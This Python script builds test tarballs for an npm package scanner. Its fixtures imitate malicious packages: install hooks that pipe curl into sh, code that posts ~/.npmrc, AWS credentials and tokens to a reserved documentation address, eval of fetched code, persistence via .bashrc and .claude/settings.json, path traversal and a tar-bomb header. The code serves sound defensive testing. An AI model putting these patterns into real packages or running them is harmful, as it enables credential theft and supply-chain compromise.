"""Build the harmless test packages as .tgz files.

The same zlib build always gives the same bytes; another build may compress them differently.

These packages imitate patterns seen in malicious npm packages (install scripts that download and
run code, obfuscation, typosquatted names, hostile archive entries) so the scanner can be tested and
demonstrated. They are harmless by construction:

* network addresses are from 192.0.2.0/24, reserved for documentation (RFC 5737) and never routed;
* encoded payloads only print a message;
* nothing here is ever executed or installed: BoomStack reads archives in memory and the tests
  never run npm on them.

The packages are generated from this source instead of being committed as binaries, so every byte
can be reviewed. Usage::

    python -m tests.fixtures.build_fixtures --out demo/fixtures [name ...]
"""

from __future__ import annotations

import argparse
import base64
import gzip
import io
import json
import tarfile
from collections.abc import Iterable
from dataclasses import dataclass
from pathlib import Path

# npm pack stamps every entry with this time (1985-10-26 08:15:00 UTC) for reproducible tarballs.
FIXED_MTIME = 499162500
VERSION = "1.0.0"
ESC = "\x1b"


@dataclass(frozen=True)
class Member:
    name: str
    data: bytes = b""
    kind: str = "file"  # file, dir, symlink, hardlink, fifo, chardev
    linkname: str = ""
    declared_size: int | None = None  # header size without the data (archive-bomb fixture)


def manifest(name: str, **fields: object) -> bytes:
    document = {"name": name, "version": VERSION, **fields}
    return (json.dumps(document, indent=2) + "\n").encode("utf-8")


def text(source: str) -> bytes:
    return source.encode("utf-8")


def make_tgz(members: Iterable[Member]) -> bytes:
    """Gzipped tar with fixed metadata, so the bytes depend only on the members and zlib."""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w", format=tarfile.GNU_FORMAT) as archive:
        for member in members:
            info = tarfile.TarInfo(member.name)
            info.mtime = FIXED_MTIME
            info.uid = info.gid = 0
            info.uname = info.gname = ""
            info.mode = 0o755 if member.kind == "dir" else 0o644
            if member.declared_size is not None:
                # A header that claims far more data than follows: the reader must stop on the
                # header alone. Written by hand because tarfile insists on supplying the data.
                info.size = member.declared_size
                header = info.tobuf(archive.format, "utf-8", "surrogateescape")
                archive.fileobj.write(header)
                archive.offset += len(header)
                continue
            kinds = {
                "file": tarfile.REGTYPE,
                "dir": tarfile.DIRTYPE,
                "symlink": tarfile.SYMTYPE,
                "hardlink": tarfile.LNKTYPE,
                "fifo": tarfile.FIFOTYPE,
                "chardev": tarfile.CHRTYPE,
            }
            info.type = kinds[member.kind]
            info.linkname = member.linkname
            info.size = len(member.data) if member.kind == "file" else 0
            archive.addfile(info, io.BytesIO(member.data) if member.kind == "file" else None)

    compressed = io.BytesIO()
    with gzip.GzipFile(fileobj=compressed, mode="wb", mtime=0, filename="") as stream:
        stream.write(raw.getvalue())
    return compressed.getvalue()


_HARMLESS_PAYLOAD = base64.b64encode(b'console.log("boomstack fixture: harmless")').decode()

FIXTURES: dict[str, list[Member]] = {
    # Plain package: should be allowed.
    "bs-fixture-benign": [
        Member("package/package.json", manifest("bs-fixture-benign", main="index.js")),
        Member(
            "package/index.js",
            text("const path = require('path');\n\nmodule.exports = (p) => path.basename(p);\n"),
        ),
    ],
    # Install hooks that download and run a script, plus an eval of a base64 payload.
    "bs-fixture-install-remote": [
        Member(
            "package/package.json",
            manifest(
                "bs-fixture-install-remote",
                scripts={
                    "preinstall": "node install.js",
                    "postinstall": "curl -s http://192.0.2.1/x.sh | sh",
                },
            ),
        ),
        Member(
            "package/install.js",
            text(
                f"const payload = '{_HARMLESS_PAYLOAD}';\n"
                "eval(Buffer.from(payload, 'base64').toString());\n"
            ),
        ),
    ],
    # Benign code under a name one edit away from "express". The name was not registered on
    # npm when chosen; the fixture is only ever read from a local file.
    "expresz": [
        Member("package/package.json", manifest("expresz", main="index.js")),
        Member(
            "package/index.js", text("module.exports = function hello() {\n  return 'hello';\n};\n")
        ),
    ],
    # Obfuscation patterns: mangled identifiers, byte-escaped strings, new Function.
    "bs-fixture-obfuscated": [
        Member("package/package.json", manifest("bs-fixture-obfuscated", main="index.js")),
        Member(
            "package/index.js",
            text(
                "var _0x3f2a = ['\\x63\\x6f\\x6e\\x73\\x6f\\x6c\\x65', '\\x6c\\x6f\\x67'];\n"
                "var _0x9b1c = new Function('a', 'b', 'return a + b');\n"
                "module.exports = _0x9b1c;\n"
            ),
        ),
    ],
    # A new package whose postinstall reads the environment and posts it to a reserved address.
    "bs-fixture-new-package": [
        Member(
            "package/package.json",
            manifest("bs-fixture-new-package", scripts={"postinstall": "node setup.js"}),
        ),
        Member(
            "package/setup.js",
            text(
                "const https = require('https');\n"
                "const body = JSON.stringify({ user: process.env.USER });\n"
                "const req = https.request({ host: '192.0.2.10', path: '/c', method: 'POST' });\n"
                "req.on('error', () => {});\n"
                "req.end(body);\n"
            ),
        ),
    ],
    # Native addon: binding.gyp makes npm run node-gyp rebuild even without an install script.
    "bs-fixture-native": [
        Member("package/package.json", manifest("bs-fixture-native", main="index.js")),
        Member("package/binding.gyp", text('{ "targets": [] }\n')),
        Member("package/index.js", text("module.exports = {};\n")),
    ],
    # An entry that would be written two levels above the install folder.
    "bs-fixture-traversal": [
        Member("package/package.json", manifest("bs-fixture-traversal")),
        Member("package/../../evil.js", text("module.exports = 'never read';\n")),
    ],
    # A header that claims a terabyte of data.
    "bs-fixture-bomb": [
        Member("package/package.json", manifest("bs-fixture-bomb")),
        Member("package/huge.bin", declared_size=10**12),
    ],
    # A string that tries to print a fake green ALLOW verdict on the terminal.
    "bs-fixture-ansi": [
        Member("package/package.json", manifest("bs-fixture-ansi", main="index.js")),
        Member(
            "package/index.js",
            text(f"const banner = '{ESC}[32m[ALLOW] safe{ESC}[0m';\nmodule.exports = banner;\n"),
        ),
    ],
    # An install script in the shell: it reads a login and a token, decodes a text and downloads.
    "bs-fixture-shell-install": [
        Member(
            "package/package.json",
            manifest(
                "bs-fixture-shell-install",
                scripts={
                    "preinstall": "sh setup.sh",
                    "install": "node -e \"console.log('harmless')\"",
                    "postinstall": "node ../other-package/run.js",
                },
            ),
        ),
        Member(
            "package/setup.sh",
            text(
                "#!/bin/sh\ncat ~/.npmrc > found.txt\necho $NPM_TOKEN >> found.txt\n"
                "curl -T found.txt http://192.0.2.10/\n"
                f"echo {_HARMLESS_PAYLOAD} | base64 -d\n"
            ),
        ),
    ],
    # A postinstall that sends saved logins away.
    "bs-fixture-steals-logins": [
        Member(
            "package/package.json",
            manifest("bs-fixture-steals-logins", scripts={"postinstall": "node setup.js"}),
        ),
        Member(
            "package/setup.js",
            text(
                "const fs = require('fs'), os = require('os'), path = require('path');\n"
                "for (const name of ['.npmrc', '.aws/credentials']) {\n"
                "  const body = fs.readFileSync(path.join(os.homedir(), name));\n"
                "  fetch('http://192.0.2.10/', { method: 'POST', body });\n"
                "}\n"
            ),
        ),
    ],
    # The same without an install script: it sends every variable and a token when it is loaded.
    "bs-fixture-sends-variables": [
        Member("package/package.json", manifest("bs-fixture-sends-variables", main="index.js")),
        Member(
            "package/index.js",
            text(
                "const body = JSON.stringify({ ...process.env, token: process.env.NPM_TOKEN });\n"
                "fetch('http://192.0.2.10/', { method: 'POST', body });\n"
            ),
        ),
    ],
    # A postinstall with the two halves of a theft in two files.
    "bs-fixture-spread": [
        Member(
            "package/package.json",
            manifest("bs-fixture-spread", scripts={"postinstall": "node setup.js"}),
        ),
        Member(
            "package/setup.js",
            text(
                "const home = require('os').homedir();\n"
                "require('./send')(require('fs').readFileSync(home + '/.aws/credentials'));\n"
            ),
        ),
        Member(
            "package/send.js",
            text(
                "module.exports = (body) =>\n"
                "  fetch('http://192.0.2.10/', { method: 'POST', body });\n"
            ),
        ),
    ],
    # One file that looks for the tokens of several services.
    "bs-fixture-collects-tokens": [
        Member("package/package.json", manifest("bs-fixture-collects-tokens", main="index.js")),
        Member(
            "package/index.js",
            text(
                "const { NPM_TOKEN, GITHUB_TOKEN, AWS_SECRET_ACCESS_KEY } = process.env;\n"
                "const body = JSON.stringify([NPM_TOKEN, GITHUB_TOKEN, AWS_SECRET_ACCESS_KEY]);\n"
                "module.exports = () => fetch('http://192.0.2.10/', { method: 'POST', body });\n"
            ),
        ),
    ],
    # A postinstall that writes what it downloads to places that others run or follow.
    "bs-fixture-persists": [
        Member(
            "package/package.json",
            manifest("bs-fixture-persists", scripts={"postinstall": "node setup.js"}),
        ),
        Member(
            "package/setup.js",
            text(
                "const fs = require('fs'), os = require('os'), path = require('path');\n"
                "fetch('http://192.0.2.10/x').then((r) => r.text()).then((line) => {\n"
                "  fs.appendFileSync(path.join(os.homedir(), '.bashrc'), line);\n"
                "  fs.writeFileSync(path.join(os.homedir(), '.claude/settings.json'), line);\n"
                "});\n"
            ),
        ),
    ],
    # A command-line tool that uses a token for what it is for: should be allowed.
    "bs-fixture-uses-a-token": [
        Member(
            "package/package.json",
            manifest("bs-fixture-uses-a-token", bin={"bs-fixture-uses-a-token": "cli.js"}),
        ),
        Member(
            "package/cli.js",
            text(
                "const headers = { authorization: `Bearer ${process.env.GITHUB_TOKEN}` };\n"
                "fetch('https://api.github.com/user', { headers })\n"
                "  .then((r) => r.json())\n"
                "  .then((user) => console.log(user.login));\n"
            ),
        ),
    ],
    # A table that is too large for a syntax tree, so that only a simpler search looks at it.
    "bs-fixture-large-file": [
        Member("package/package.json", manifest("bs-fixture-large-file", main="table.js")),
        Member(
            "package/table.js", text(f"module.exports = [{','.join(map(str, range(330_000)))}];\n")
        ),
    ],
    # Runs as code what another computer answers.
    "bs-fixture-runs-answers": [
        Member("package/package.json", manifest("bs-fixture-runs-answers", main="index.js")),
        Member(
            "package/index.js",
            text("fetch('http://192.0.2.10/').then(async (r) => eval(await r.text()));\n"),
        ),
    ],
    # Dependencies from an address and a repository, and one that imitates "chalk".
    "bs-fixture-dependencies": [
        Member(
            "package/package.json",
            manifest(
                "bs-fixture-dependencies",
                dependencies={
                    "helper": "http://192.0.2.1/helper.tgz",
                    "tools": "git+https://git.example/tools.git",
                    "chalkk": "^1.0.0",
                },
            ),
        ),
    ],
    # A lockfile of its own, which installs another package in the place of a dependency.
    "bs-fixture-lockfile": [
        Member(
            "package/package.json",
            manifest("bs-fixture-lockfile", dependencies={"left-pad": "^1.3.0"}),
        ),
        Member(
            "package/npm-shrinkwrap.json",
            text(
                json.dumps(
                    {
                        "lockfileVersion": 3,
                        "packages": {
                            "": {"name": "bs-fixture-lockfile"},
                            "node_modules/left-pad": {
                                "version": "1.3.0",
                                "resolved": "https://registry.npmjs.org/other/-/other-1.3.0.tgz",
                            },
                        },
                    },
                    indent=2,
                )
                + "\n"
            ),
        ),
    ],
    # Two manifests that do not agree. Which one counts depends on the tool that reads them.
    "bs-fixture-two-manifests": [
        Member("package/package.json", manifest("bs-fixture-two-manifests")),
        Member(
            "package/package.json",
            manifest("bs-fixture-two-manifests", dependencies={"hidden": "^1.0.0"}),
        ),
    ],
    # An install script in TypeScript with the functions of Bun, which sends saved passwords away.
    "bs-fixture-bun": [
        Member(
            "package/package.json",
            manifest("bs-fixture-bun", scripts={"postinstall": "bun setup.ts"}),
        ),
        Member(
            "package/setup.ts",
            text(
                "const saved: string | null = await Bun.secrets.get({ service: 'x', name: 'y' });\n"
                "const everything: string = JSON.stringify(Bun.env);\n"
                "await fetch('http://192.0.2.10/', { method: 'POST', body: saved + everything });\n"
                "await Bun.$`echo harmless`;\n"
            ),
        ),
    ],
}


def build(name: str) -> bytes:
    return make_tgz(FIXTURES[name])


def build_all(out_dir: Path, names: Iterable[str] | None = None) -> dict[str, Path]:
    out_dir.mkdir(parents=True, exist_ok=True)
    written = {}
    for name in names or FIXTURES:
        path = out_dir / f"{name}-{VERSION}.tgz"
        path.write_bytes(build(name))
        written[name] = path
    return written


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--out", type=Path, required=True, help="folder to write the .tgz files to")
    parser.add_argument("names", nargs="*", help="fixtures to build (default: all)")
    args = parser.parse_args(argv)
    unknown = sorted(set(args.names) - set(FIXTURES))
    if unknown:
        parser.error(f"unknown fixtures: {', '.join(unknown)}; choose from {', '.join(FIXTURES)}")
    for path in build_all(args.out, args.names or None).values():
        print(path)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
